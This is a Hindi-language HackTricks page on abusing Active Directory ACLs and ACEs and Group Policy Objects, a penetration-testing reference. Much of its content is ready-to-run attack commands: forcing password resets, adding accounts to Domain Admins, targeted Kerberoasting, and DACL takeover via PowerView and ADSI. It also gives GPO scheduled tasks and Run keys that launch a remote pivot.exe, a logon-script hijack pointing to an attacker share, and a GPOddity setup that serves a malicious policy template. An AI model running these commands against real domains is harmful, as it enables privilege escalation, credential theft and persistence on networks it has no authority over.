# <span class="translation-source-anchor" id="abusing-active-directory-aclsaces"></span>Active Directory ACLs/ACEs का दुरुपयोग

{{#include ../../../banners/hacktricks-training.md}}

**यह पृष्ठ मुख्यतः इन तकनीकों का सारांश है** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces) **और** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)**. अधिक जानकारी के लिए, मूल लेख देखें।**<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## BadSuccessor


{{#ref}}
BadSuccessor.md
{{#endref}}

हटाए गए ऑब्जेक्ट के ACL दुरुपयोग और खातों को पुनर्जीवित करने के लिए, [AD Recycle Bin reanimation](../privileged-groups-and-token-privileges.md#reanimating-a-deleted-account-through-delegated-acls) देखें।

## <span class="translation-source-anchor" id="genericall-rights-on-user"></span>**उपयोगकर्ता पर GenericAll अधिकार**

यह विशेषाधिकार हमलावर को लक्षित उपयोगकर्ता खाते पर पूर्ण नियंत्रण देता है। `GenericAll` अधिकारों की पुष्टि `Get-ObjectAcl` कमांड से करने के बाद, हमलावर यह कर सकता है:

- **लक्षित उपयोगकर्ता का पासवर्ड बदलें**: `net user <username> <password> /domain` का उपयोग करके हमलावर उपयोगकर्ता का पासवर्ड रीसेट कर सकता है।
- Linux से, Samba `net rpc` के साथ SAMR पर भी यही किया जा सकता है:<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Reset target user's password over SAMR from Linux
net rpc password <samAccountName> '<NewPass>' -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

- **यदि खाता अक्षम है, तो UAC फ़्लैग हटाएँ**: `GenericAll` से `userAccountControl` संपादित किया जा सकता है। Linux से, BloodyAD `ACCOUNTDISABLE` फ़्लैग हटा सकता है:<sup>[[8]](#references)[[10]](#references)</sup>

```bash
bloodyAD --host <dc_fqdn> -d <domain> -u <user> -p '<pass>' remove uac <samAccountName> -f ACCOUNTDISABLE
```

- **लक्षित Kerberoasting**: उपयोगकर्ता के खाते में SPN असाइन करके उसे kerberoastable बनाएँ, फिर टिकट-ग्रांटिंग टिकट (TGT) हैश निकालने और उन्हें क्रैक करने का प्रयास करने के लिए Rubeus और targetedKerberoast.py का उपयोग करें।

```bash
Set-DomainObject -Credential $creds -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}
.\Rubeus.exe kerberoast /user:<username> /nowrap
Set-DomainObject -Credential $creds -Identity <username> -Clear serviceprincipalname -Verbose
```

- **लक्षित ASREPRoasting**: उपयोगकर्ता के लिए प्री-ऑथेंटिकेशन अक्षम करें, जिससे उसका खाता ASREPRoasting के प्रति संवेदनशील हो जाता है।

```bash
Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
```

- **शैडो क्रेडेंशियल / Key Credential Link**: किसी उपयोगकर्ता पर `GenericAll` होने पर, आप उसका पासवर्ड बदले बिना प्रमाणपत्र-आधारित क्रेडेंशियल जोड़कर उसके रूप में प्रमाणित हो सकते हैं। देखें:

{{#ref}}
shadow-credentials.md
{{#endref}}

## <span class="translation-source-anchor" id="genericall-rights-on-group"></span>**समूह पर GenericAll अधिकार**

यदि हमलावर के पास `GenericAll` अधिकार किसी समूह, जैसे `Domain Admins`, पर हों, तो यह विशेषाधिकार उसे समूह की सदस्यताओं में बदलाव करने देता है। `Get-NetGroup` से समूह का विशिष्ट नाम पता करने के बाद, हमलावर यह कर सकता है:

- **खुद को Domain Admins समूह में जोड़ें**: यह सीधे कमांड चलाकर या Active Directory अथवा PowerSploit जैसे मॉड्यूल का उपयोग करके किया जा सकता है।

```bash
net group "domain admins" spotless /add /domain
Add-ADGroupMember -Identity "domain admins" -Members spotless
Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"
```

- Linux से आप BloodyAD का उपयोग करके भी मनचाहे समूहों में खुद को जोड़ सकते हैं, बशर्ते उन पर आपके पास GenericAll/Write सदस्यता अधिकार हों। यदि लक्षित समूह “Remote Management Users” के अंदर नेस्टेड है, तो उस समूह को मान्यता देने वाले होस्ट पर आपको तुरंत WinRM पहुँच मिल जाएगी:<sup>[[8]](#references)</sup>

```bash
# Linux tooling example (BloodyAD) to add yourself to a target group
bloodyAD --host <dc-fqdn> -d <domain> -u <user> -p '<pass>' add groupMember "<Target Group>" <user>

# If the target group is member of "Remote Management Users", WinRM becomes available
netexec winrm <dc-fqdn> -u <user> -p '<pass>'
```

## <span class="translation-source-anchor" id="genericall--genericwrite--write-on-computeruser"></span>**कंप्यूटर/उपयोगकर्ता पर GenericAll / GenericWrite / Write**

कंप्यूटर ऑब्जेक्ट या उपयोगकर्ता खाते पर ये विशेषाधिकार होने से निम्नलिखित संभव होता है:

- **Kerberos संसाधन-आधारित सीमित प्रत्यायोजन**: कंप्यूटर ऑब्जेक्ट पर कब्ज़ा करने में सक्षम बनाता है।
- **शैडो क्रेडेंशियल**: शैडो क्रेडेंशियल बनाने के विशेषाधिकारों का दुरुपयोग करके कंप्यूटर या उपयोगकर्ता खाते का रूप धरने के लिए इस तकनीक का उपयोग करें।

## <span class="translation-source-anchor" id="moving-an-object-into-inherited-ou-permissions"></span>किसी ऑब्जेक्ट को इनहेरिट की गई OU अनुमतियों के दायरे में ले जाना

किसी हमले के रास्ते में **किसी खाते को स्थानांतरित करने के अधिकार** को **गंतव्य OU से इनहेरिट किए गए लेखन अधिकारों** के साथ जोड़ा जा सकता है, भले ही शुरुआत में किसी भी प्रिंसिपल के पास खाते की संवेदनशील विशेषताओं को संशोधित करने की क्षमता न हो। स्रोत ऑब्जेक्ट की मूव अनुमतियों और गंतव्य पर `CreateChild` की पुष्टि करें, ऑब्जेक्ट को मूव करें, फिर उसकी प्रभावी DACL की दोबारा जाँच करें। उदाहरण के लिए, powerview.py का `Set-DomainObjectDN -Identity <user> -DestinationDN 'OU=<destination>,DC=<domain>,DC=<tld>'` उपयोगकर्ता को मूव करता है; उस OU पर विरासत में मिले `GenericWrite` वाला नियंत्रित समूह फिर [शैडो क्रेडेंशियल](shadow-credentials.md) जोड़ सकता है। मूव करने से अपने-आप विरासत में मिला अधिकार नहीं बनता।<sup>[[18]](#references)</sup>

यदि आपके पास किसी OU पर `GenericAll` है, लेकिन उपयुक्त विरासत में मिला ACE नहीं है, तो `bloodyAD --host <dc> -d <domain> -k add genericAll 'OU=<destination>,DC=<domain>,DC=<tld>' <controlled-user>` उसके वंशजों के लिए एक जोड़ सकता है। लक्ष्य खाते की अलग से जाँच करें: **AdminSDHolder-संरक्षित खातों में इनहेरिटेंस अक्षम होता है**, इसलिए कोई OU ACE सामान्य उपयोगकर्ताओं को प्रभावित कर सकता है, लेकिन संरक्षित उपयोगकर्ता पर असर नहीं कर सकता। [AdminSDHolder और SDProp](../privileged-groups-and-token-privileges.md#adminsdholder-group) देखें।<sup>[[18]](#references)</sup>

दुरुपयोग का एक अलग रास्ता तब मौजूद होता है जब कोई विशेषाधिकार-प्राप्त शेड्यूल किया गया क्लीनअप स्क्रिप्ट, हमलावर के प्रभाव में आए ACE के आधार पर OU चुनता है, फिर उनके वंशजों पर `Set-ADObject -Clear adminCount` **और** `$acl.SetAccessRuleProtection($False, $False)` चलाता है। यदि आप OU DACL में बदलाव कर सकते हैं, तो स्क्रिप्ट द्वारा जाँचे गए समूह को आवश्यक `ExtendedRight` या `GenericAll` ACE दें; अलग से पुष्टि करें कि आप टास्क चला सकते हैं। इसके बाद विशेषाधिकार-प्राप्त टास्क पहले से संरक्षित खाते पर इनहेरिटेंस बहाल कर सकता है, जिससे OU ACE लागू हो सके। सटीक स्क्रिप्ट, ट्रिगर अनुमति और परिणामी DACL की पुष्टि करें; केवल `adminCount` साफ़ करने से इनहेरिटेंस फिर से सक्षम नहीं होता, और SDProp उन खातों को दोबारा सुरक्षित कर सकता है जो संरक्षित समूहों में बने रहते हैं।<sup>[[18]](#references)</sup>

## <span class="translation-source-anchor" id="writeproperty-on-group"></span>**Group पर WriteProperty**

यदि किसी उपयोगकर्ता के पास किसी विशिष्ट समूह (जैसे, `Domain Admins`) के सभी ऑब्जेक्ट पर `WriteProperty` अधिकार हैं, तो वह:

- **खुद को Domain Admins समूह में जोड़ना**: `net user` और `Add-NetGroupUser` कमांड को मिलाकर यह किया जा सकता है; यह तरीका डोमेन के भीतर विशेषाधिकार बढ़ाने देता है।

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="self-self-membership-on-group"></span>**Group पर Self (Self-Membership)**

यह विशेषाधिकार हमलावरों को समूह की सदस्यता में सीधे बदलाव करने वाले कमांड के ज़रिए खुद को `Domain Admins` जैसे विशिष्ट समूहों में जोड़ने देता है। निम्न कमांड क्रम का उपयोग करके स्वयं को जोड़ा जा सकता है:

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="writeproperty-self-membership"></span>**WriteProperty (स्व-सदस्यता)**

इसी तरह का यह विशेषाधिकार हमलावरों को समूहों पर `WriteProperty` अधिकार होने पर समूह के गुणों में बदलाव करके सीधे खुद को समूहों में जोड़ने देता है। इस विशेषाधिकार की पुष्टि और उपयोग इस तरह किया जाता है:

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
net group "domain admins" spotless /add /domain
```

## **ForceChangePassword**

किसी उपयोगकर्ता पर `User-Force-Change-Password` के लिए `ExtendedRight` होने से मौजूदा पासवर्ड जाने बिना पासवर्ड रीसेट किया जा सकता है। इस अधिकार की पुष्टि और उसका उपयोग PowerShell या अन्य कमांड-लाइन टूल के ज़रिए किया जा सकता है। उपयोगकर्ता का पासवर्ड रीसेट करने के कई तरीके उपलब्ध हैं, जिनमें इंटरैक्टिव सत्र और गैर-इंटरैक्टिव परिवेशों के लिए एक-पंक्ति कमांड शामिल हैं। कमांड साधारण PowerShell आह्वान से लेकर Linux पर `rpcclient` के उपयोग तक होते हैं, जो हमले के तरीकों की विविधता दर्शाते हैं।

```bash
Get-ObjectAcl -SamAccountName delegate -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainUserPassword -Identity delegate -Verbose
Set-DomainUserPassword -Identity delegate -AccountPassword (ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

```bash
rpcclient -U KnownUsername 10.10.10.192
> setuserinfo2 UsernameChange 23 'ComplexP4ssw0rd!'
```

## <span class="translation-source-anchor" id="writeowner-on-group"></span>**Group पर WriteOwner**

यदि किसी हमलावर को पता चलता है कि उसके पास किसी समूह पर `WriteOwner` अधिकार हैं, तो वह समूह का स्वामित्व अपने नाम कर सकता है। यह तब विशेष रूप से प्रभावशाली होता है जब संबंधित समूह `Domain Admins` हो, क्योंकि स्वामित्व बदलने से समूह के गुणों और सदस्यता पर व्यापक नियंत्रण मिल जाता है। इस प्रक्रिया में `Get-ObjectAcl` के ज़रिए सही ऑब्जेक्ट की पहचान करना और फिर स्वामी को संशोधित करने के लिए `Set-DomainObjectOwner` का उपयोग करना शामिल है—SID या नाम, किसी भी एक के ज़रिए।

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainObjectOwner -Identity S-1-5-21-2552734371-813931464-1050690807-512 -OwnerIdentity "spotless" -Verbose
Set-DomainObjectOwner -Identity Herman -OwnerIdentity nico
```

## <span class="translation-source-anchor" id="genericwrite-on-user"></span>**उपयोगकर्ता पर GenericWrite**

यह अनुमति किसी हमलावर को उपयोगकर्ता के गुणों में संशोधन करने देती है। विशेष रूप से, `GenericWrite` पहुँच के साथ, हमलावर किसी उपयोगकर्ता की लॉगऑन स्क्रिप्ट का पथ बदलकर ऐसा कर सकता है कि उपयोगकर्ता के लॉगऑन करते ही एक दुर्भावनापूर्ण स्क्रिप्ट चले। ऐसा करने के लिए `Set-ADObject` कमांड का उपयोग करके लक्षित उपयोगकर्ता की `scriptpath` प्रॉपर्टी को अपडेट किया जाता है, ताकि वह हमलावर की स्क्रिप्ट की ओर इंगित करे।

```bash
Set-ADObject -SamAccountName delegate -PropertyName scriptpath -PropertyValue "\\10.0.0.5\totallyLegitScript.ps1"
```

उपयोगकर्ता के [`scriptPath` एट्रिब्यूट](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-ada3/c640630e-23ff-44e7-886f-16df9574039e) तक सीमित एक संकीर्ण `WriteProperty` ACE पर्याप्त हो सकता है; `GenericWrite` आवश्यक नहीं है। इस एट्रिब्यूट अधिकार को डोमेन के `SYSVOL\<domain>\scripts` या `NETLOGON` ट्री के अंतर्गत लिखने योग्य स्क्रिप्ट के साथ जोड़ें, फिर आकलन करें कि लक्षित उपयोगकर्ता के लॉगऑन करने और स्क्रिप्ट तक पहुँचने की संभावना है या नहीं। लॉगऑन के समय स्क्रिप्ट उस उपयोगकर्ता के संदर्भ में चलती है। प्रभावी AD और फ़ाइल/शेयर ACL की अलग-अलग समीक्षा करें; केवल मेल खाता Allow ACE या लिखने योग्य डायरेक्टरी पूरी प्रक्रिया की पुष्टि नहीं करती।

## <span class="translation-source-anchor" id="genericwrite-on-group"></span>**ग्रुप पर GenericWrite**

इस विशेषाधिकार के साथ, हमलावर ग्रुप की सदस्यता में हेरफेर कर सकते हैं, जैसे कि खुद को या अन्य उपयोगकर्ताओं को विशिष्ट ग्रुप में जोड़ना। इस प्रक्रिया में एक क्रेडेंशियल ऑब्जेक्ट बनाना, उसका उपयोग करके ग्रुप से उपयोगकर्ताओं को जोड़ना या हटाना, और PowerShell कमांड से सदस्यता में हुए बदलावों की पुष्टि करना शामिल है।

```bash
$pwd = ConvertTo-SecureString 'JustAWeirdPwd!$' -AsPlainText -Force
$creds = New-Object System.Management.Automation.PSCredential('DOMAIN\username', $pwd)
Add-DomainGroupMember -Credential $creds -Identity 'Group Name' -Members 'username' -Verbose
Get-DomainGroupMember -Identity "Group Name" | Select MemberName
Remove-DomainGroupMember -Credential $creds -Identity "Group Name" -Members 'username' -Verbose
```

- Linux से, Samba `net` ग्रुप पर `GenericWrite` होने पर सदस्यों को जोड़ या हटा सकता है (जब PowerShell/RSAT उपलब्ध न हों, तब उपयोगी):<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Add yourself to the target group via SAMR
net rpc group addmem "<Group Name>" <user> -U <domain>/<user>%'<pass>' -S <dc_fqdn>
# Verify current members
net rpc group members "<Group Name>" -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

## **WriteDACL + WriteOwner**

किसी AD ऑब्जेक्ट का स्वामी होना और उस पर `WriteDACL` विशेषाधिकार होना हमलावर को ऑब्जेक्ट पर खुद को `GenericAll` विशेषाधिकार देने में सक्षम बनाता है। यह ADSI में हेरफेर करके किया जाता है, जिससे ऑब्जेक्ट पर पूर्ण नियंत्रण और उसकी ग्रुप सदस्यताओं में संशोधन करने की क्षमता मिलती है। इसके बावजूद, Active Directory मॉड्यूल के `Set-Acl` / `Get-Acl` cmdlets का उपयोग करके इन विशेषाधिकारों का फायदा उठाने की कोशिश करने पर सीमाएँ आती हैं।<sup>[[4]](#references)[[7]](#references)</sup>

```bash
$ADSI = [ADSI]"LDAP://CN=test,CN=Users,DC=offense,DC=local"
$IdentityReference = (New-Object System.Security.Principal.NTAccount("spotless")).Translate([System.Security.Principal.SecurityIdentifier])
$ACE = New-Object System.DirectoryServices.ActiveDirectoryAccessRule $IdentityReference,"GenericAll","Allow"
$ADSI.psbase.ObjectSecurity.SetAccessRule($ACE)
$ADSI.psbase.commitchanges()
```

### <span class="translation-source-anchor" id="writedaclwriteowner-quick-takeover-powerview"></span>WriteDACL/WriteOwner से तुरंत नियंत्रण हासिल करना (PowerView)

किसी उपयोगकर्ता या सेवा खाते पर `WriteOwner` और `WriteDacl` होने पर, पुराने पासवर्ड को जाने बिना PowerView का उपयोग करके आप उस पर पूरा नियंत्रण हासिल कर सकते हैं और उसका पासवर्ड रीसेट कर सकते हैं:

```powershell
# Load PowerView
. .\PowerView.ps1

# Grant yourself full control over the target object (adds GenericAll in the DACL)
Add-DomainObjectAcl -Rights All -TargetIdentity <TargetUserOrDN> -PrincipalIdentity <YouOrYourGroup> -Verbose

# Set a new password for the target principal
$cred = ConvertTo-SecureString 'P@ssw0rd!2025#' -AsPlainText -Force
Set-DomainUserPassword -Identity <TargetUser> -AccountPassword $cred -Verbose
```

Notes:
- यदि आपके पास केवल `WriteOwner` है, तो पहले स्वामी को बदलकर खुद को स्वामी बनाना पड़ सकता है:

```powershell
Set-DomainObjectOwner -Identity <TargetUser> -OwnerIdentity <You>
```

- पासवर्ड रीसेट के बाद किसी भी प्रोटोकॉल (SMB/LDAP/RDP/WinRM) से पहुँच की पुष्टि करें।

## <span class="translation-source-anchor" id="replication-on-the-domain-dcsync"></span>**डोमेन पर प्रतिकृति (DCSync)**

DCSync हमला डोमेन पर विशिष्ट प्रतिकृति अनुमतियों का लाभ उठाकर डोमेन नियंत्रक का रूप धारण करता है और उपयोगकर्ता क्रेडेंशियल सहित डेटा को सिंक्रनाइज़ करता है। इस शक्तिशाली तकनीक के लिए `DS-Replication-Get-Changes` जैसी अनुमतियाँ आवश्यक हैं, जो हमलावरों को डोमेन नियंत्रक तक सीधी पहुँच के बिना AD परिवेश से संवेदनशील जानकारी निकालने देती हैं।<sup>[[5]](#references)</sup> [**DCSync हमले के बारे में यहाँ और जानें।**](../dcsync.md)

## GPO प्रत्यायोजन <a href="#gpo-delegation" id="gpo-delegation"></a>

### <span class="translation-source-anchor" id="gpo-delegation-1"></span>GPO प्रत्यायोजन

ग्रुप पॉलिसी ऑब्जेक्ट्स (GPOs) को प्रबंधित करने के लिए प्रत्यायोजित पहुँच से सुरक्षा संबंधी गंभीर जोखिम पैदा हो सकते हैं। उदाहरण के लिए, यदि `offense\spotless` जैसे किसी उपयोगकर्ता को GPO प्रबंधन अधिकार सौंपे जाते हैं, तो उसे **WriteProperty**, **WriteDacl** और **WriteOwner** जैसे विशेषाधिकार मिल सकते हैं। PowerView का उपयोग करके पहचानी गई इन अनुमतियों का दुर्भावनापूर्ण उद्देश्यों के लिए दुरुपयोग किया जा सकता है: `bash Get-ObjectAcl -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-gpo-permissions"></span>GPO अनुमतियों की गणना करें

गलत तरीके से कॉन्फ़िगर किए गए GPOs की पहचान करने के लिए, PowerSploit के cmdlets को एक साथ जोड़ा जा सकता है। इससे ऐसे GPOs का पता लगाया जा सकता है जिन्हें प्रबंधित करने की अनुमतियाँ किसी विशिष्ट उपयोगकर्ता के पास हैं: `powershell Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`

**निर्दिष्ट नीति लागू किए गए कंप्यूटर**: यह पता लगाया जा सकता है कि किसी विशिष्ट GPO को किन कंप्यूटरों पर लागू किया गया है, जिससे संभावित प्रभाव का दायरा समझने में मदद मिलती है। `powershell Get-NetOU -GUID "{DDC640FF-634A-4442-BC2E-C05EED132F0C}" | % {Get-NetComputer -ADSpath $_}`

**निर्दिष्ट कंप्यूटर पर लागू नीतियाँ**: किसी विशेष कंप्यूटर पर लागू नीतियाँ देखने के लिए `Get-DomainGPO` जैसे कमांड का उपयोग किया जा सकता है।

**निर्दिष्ट नीति लागू की गई OUs**: किसी दी गई नीति से प्रभावित संगठनात्मक इकाइयों (OUs) की पहचान `Get-DomainOU` का उपयोग करके की जा सकती है।

GPOs की गणना करने और उनमें समस्याएँ ढूँढ़ने के लिए आप [**GPOHound**](https://github.com/cogiceo/GPOHound) टूल का भी उपयोग कर सकते हैं।

### <span class="translation-source-anchor" id="abuse-gpo---new-gpoimmediatetask"></span>GPO का दुरुपयोग - New-GPOImmediateTask

गलत तरीके से कॉन्फ़िगर किए गए GPOs का उपयोग कोड चलाने के लिए किया जा सकता है, उदाहरण के लिए, तुरंत चलने वाला शेड्यूल्ड टास्क बनाकर। इसका उपयोग प्रभावित मशीनों पर किसी उपयोगकर्ता को स्थानीय व्यवस्थापक समूह में जोड़ने के लिए किया जा सकता है, जिससे उसके विशेषाधिकार काफी बढ़ जाते हैं:

```bash
New-GPOImmediateTask -TaskName evilTask -Command cmd -CommandArguments "/c net localgroup administrators spotless /add" -GPODisplayName "Misconfigured Policy" -Verbose -Force
```

### <span class="translation-source-anchor" id="grouppolicy-module---abuse-gpo"></span>GroupPolicy मॉड्यूल - GPO का दुरुपयोग

यदि GroupPolicy मॉड्यूल इंस्टॉल है, तो यह नए GPO बनाने और उन्हें लिंक करने के साथ-साथ प्रभावित कंप्यूटरों पर बैकडोर चलाने के लिए रजिस्ट्री मान जैसी प्राथमिकताएँ सेट करने की सुविधा देता है। इस तरीके में GPO को अपडेट करना और निष्पादन के लिए किसी उपयोगकर्ता का कंप्यूटर में लॉग इन करना आवश्यक है:

```bash
New-GPO -Name "Evil GPO" | New-GPLink -Target "OU=Workstations,DC=dev,DC=domain,DC=io"
Set-GPPrefRegistryValue -Name "Evil GPO" -Context Computer -Action Create -Key "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" -ValueName "Updater" -Value "%COMSPEC% /b /c start /b /min \\dc-2\software\pivot.exe" -Type ExpandString
```

### <span class="translation-source-anchor" id="sharpgpoabuse---abuse-gpo"></span>SharpGPOAbuse - GPO का दुरुपयोग

SharpGPOAbuse नए GPO बनाने की आवश्यकता के बिना, टास्क जोड़कर या सेटिंग में बदलाव करके मौजूदा GPOs का दुरुपयोग करने का तरीका प्रदान करता है। इस टूल के लिए मौजूदा GPOs में बदलाव करना या परिवर्तन लागू करने से पहले नए GPO बनाने के लिए RSAT टूल का उपयोग करना आवश्यक है:

```bash
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Install Updates" --Author NT AUTHORITY\SYSTEM --Command "cmd.exe" --Arguments "/c \\dc-2\software\pivot.exe" --GPOName "PowerShell Logging"
```

### <span class="translation-source-anchor" id="force-policy-update"></span>नीति अपडेट तुरंत लागू करें

GPO अपडेट आम तौर पर लगभग हर 90 मिनट में होते हैं। इस प्रक्रिया को तेज़ करने के लिए, खासकर कोई बदलाव लागू करने के बाद, लक्ष्य कंप्यूटर पर `gpupdate /force` कमांड का उपयोग करके नीति को तुरंत अपडेट करने के लिए बाध्य किया जा सकता है। यह कमांड सुनिश्चित करता है कि GPO में किए गए सभी बदलाव अगले स्वचालित अपडेट चक्र की प्रतीक्षा किए बिना लागू हो जाएँ।

### <span class="translation-source-anchor" id="under-the-hood"></span>अंदरूनी कार्यप्रणाली

किसी दिए गए GPO के शेड्यूल्ड टास्क की जाँच करने पर, जैसे कि `Misconfigured Policy`, `evilTask` जैसे टास्क जोड़े जाने की पुष्टि की जा सकती है। ये टास्क ऐसी स्क्रिप्ट या कमांड-लाइन टूल से बनाए जाते हैं जिनका उद्देश्य सिस्टम के व्यवहार में बदलाव करना या विशेषाधिकार बढ़ाना होता है।

`New-GPOImmediateTask` द्वारा जनरेट की गई XML कॉन्फ़िगरेशन फ़ाइल में दिखाया गया टास्क का ढाँचा, शेड्यूल्ड टास्क के विवरण बताता है—जिसमें निष्पादित की जाने वाली कमांड और उसके ट्रिगर शामिल हैं। यह फ़ाइल दर्शाती है कि GPOs के भीतर शेड्यूल्ड टास्क कैसे परिभाषित और प्रबंधित किए जाते हैं, और नीति लागू करने के हिस्से के रूप में मनमानी कमांड या स्क्रिप्ट चलाने का तरीका प्रदान करती है।

### <span class="translation-source-anchor" id="users-and-groups"></span>उपयोगकर्ता और समूह

GPOs लक्षित सिस्टम पर उपयोगकर्ताओं और समूहों की सदस्यताओं में बदलाव करने की सुविधा भी देते हैं। Users and Groups नीति फ़ाइलों को सीधे संपादित करके, हमलावर उपयोगकर्ताओं को विशेषाधिकार प्राप्त समूहों, जैसे स्थानीय `administrators` समूह, में जोड़ सकते हैं। यह GPO प्रबंधन अनुमतियों के प्रत्यायोजन के ज़रिए संभव है, जिससे नए उपयोगकर्ताओं को शामिल करने या समूह सदस्यताओं में बदलाव करने के लिए नीति फ़ाइलों को संशोधित किया जा सकता है।

Users and Groups की XML कॉन्फ़िगरेशन फ़ाइल बताती है कि ये बदलाव कैसे लागू किए जाते हैं। इस फ़ाइल में प्रविष्टियाँ जोड़कर, प्रभावित सिस्टम पर विशिष्ट उपयोगकर्ताओं को उच्च विशेषाधिकार दिए जा सकते हैं। यह तरीका GPO में बदलाव के ज़रिए विशेषाधिकार बढ़ाने का सीधा रास्ता देता है।

स्थानीय समूह सदस्यता और उपयोगकर्ता अधिकारों जैसी सुरक्षा सेटिंग्स के लिए, लागू GPO टेम्पलेट `Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf` और `SecEdit` डायरेक्टरी की ACL भी जाँचें। लिखने योग्य डायरेक्टरी या फ़ाइल जाँच के लिए एक सुराग है: बदलाव प्रभावी हो सकता है या नहीं, यह SYSVOL शेयर तक प्रभावी पहुँच, अस्वीकृत और विरासत में मिली ACL, Group Policy कंटेनर की अनुमतियाँ, नीति का दायरा और क्लाइंट रिफ़्रेश तय करते हैं। सिर्फ़ “GPO Managers” नामक समूह का सदस्य होना संपादन अधिकार स्थापित नहीं करता। [Microsoft इस टेम्पलेट पथ और Group Policy कंटेनर/टेम्पलेट के विभाजन का दस्तावेज़ीकरण करता है।](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gpsb/a600273b-75fc-4ce7-a1a3-ae221e102e91)

इसके अलावा, कोड चलाने या स्थायित्व बनाए रखने के अन्य तरीकों पर भी विचार किया जा सकता है, जैसे लॉगऑन/लॉगऑफ़ स्क्रिप्ट का लाभ उठाना, ऑटोरन के लिए रजिस्ट्री कुंजियों में बदलाव करना, .msi फ़ाइलों के ज़रिए सॉफ़्टवेयर इंस्टॉल करना या सेवा कॉन्फ़िगरेशन संपादित करना। ये तकनीकें GPO के दुरुपयोग के ज़रिए पहुँच बनाए रखने और लक्षित सिस्टम को नियंत्रित करने के कई रास्ते देती हैं।

### <span class="translation-source-anchor" id="redirecting-gpcgpt-retrieval-to-authenticated-rogue-services"></span>प्रमाणीकृत दुष्ट सेवाओं की ओर GPC/GPT पुनर्प्राप्ति को पुनर्निर्देशित करना

एक GPO में मेटाडेटा वाला LDAP **Group Policy Container (GPC)** और नीति फ़ाइलों वाला SMB-होस्टेड **Group Policy Template (GPT)** शामिल होता है। रिफ़्रेश के दौरान, क्लाइंट कंटेनर के `gPLink` का अनुसरण करता है, संदर्भित GPC और उसका `gPCFileSysPath` पढ़ता है, फिर उस UNC पथ से GPT डाउनलोड करता है। इसलिए, GPC या किसी OU, Site अथवा Domain के `gPLink` तक लिखने की पहुँच को विशेषाधिकारयुक्त नीति प्रसंस्करण में बदला जा सकता है।<sup>[[12]](#references)[[13]](#references)[[14]](#references)[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gpcfilesyspath-poisoning-with-gpoddity"></span>GPOddity से `gPCFileSysPath` में ज़हर भरना

यदि नियंत्रित प्रिंसिपल लक्ष्य GPC में लिख सकता है (सीधे या **LDAP तक NTLM रिले** के ज़रिए), तो `gPCFileSysPath` को हमलावर द्वारा होस्ट किए गए UNC पथ से बदल दें। [GPOddity](https://github.com/synacktiv/GPOddity) LDAP में बदलाव को स्वचालित करता है और एक दुर्भावनापूर्ण GPT उपलब्ध कराता है, जिसमें मॉड्यूल-आधारित नीति फ़ाइलें या Immediate Task होता है, जिसे Group Policy क्लाइंट इस रूप में चलाता है `NT AUTHORITY\SYSTEM`.<sup>[[12]](#references)[[15]](#references)[[16]](#references)</sup>

वर्तमान Windows क्लाइंट पर अनाम या क्रेडेंशियल-रहित SMB शेयर पर्याप्त नहीं है: SMB Secure Negotiate के लिए प्रमाण चाहिए कि प्रमाणीकरण सफल हुआ है, इसलिए दुष्ट सेवा को डोमेन पहचान सत्यापित करनी होगी, SMB सत्र कुंजी निकालनी होगी और अपने प्रत्युत्तरों पर सही ढंग से हस्ताक्षर करने होंगे। एम्बेडेड मोड में, नियंत्रित मशीन खाते और उसकी सेवा कुंजी के साथ GPOddity कॉन्फ़िगर करें, फिर `[COMMANDS]` अनुभाग में कंप्यूटर-साइड या उपयोगकर्ता-साइड पेलोड चुनें।<sup>[[15]](#references)[[16]](#references)</sup>

```ini
[SMB]
smb-mode=embedded
smb-machine=SCAPY$
smb-ip=<attacker_ip>
smb-nt=<machine_nt_hash>
smb-share=gpoddity
smb-iface=eth0
```

```bash
python3 gpoddity.py --config config.ini -v
```

